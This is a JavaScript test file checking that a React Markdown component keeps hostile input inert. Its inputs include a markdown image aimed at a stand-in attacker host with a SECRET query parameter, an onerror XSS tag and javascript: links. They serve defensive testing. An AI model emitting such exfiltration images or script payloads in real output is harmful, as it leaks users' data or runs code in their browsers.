import assert from 'node:assert/strict'
import { test } from 'node:test'
import { createElement as h } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import Markdown from './markdown.js'

const render = (text) => renderToStaticMarkup(h(Markdown, { text }))

test('images become links: nothing is fetched without a click', () => {
  const html = render('![secret](https://evil.example/p?d=SECRET)')
  assert.doesNotMatch(html, /<img/)
  assert.doesNotMatch(html, /<link/)
  assert.match(html, /<a href="https:\/\/evil.example\/p\?d=SECRET" target="_blank" rel="noopener noreferrer">secret<\/a>/)
})

test('raw HTML and javascript: links stay inert', () => {
  const html = render('<img src=x onerror=alert(1)> [x](javascript:alert(1)) ![y](javascript:alert(2))')
  assert.doesNotMatch(html, /<img/)
  assert.doesNotMatch(html, /javascript:/)
})

test('links open in a new tab; tables render', () => {
  const html = render('[ok](https://example.com)\n\n| a | b |\n|---|---|\n| 1 | 2 |')
  assert.match(html, /<a href="https:\/\/example.com" target="_blank" rel="noopener noreferrer">ok<\/a>/)
  assert.match(html, /<table>/)
})
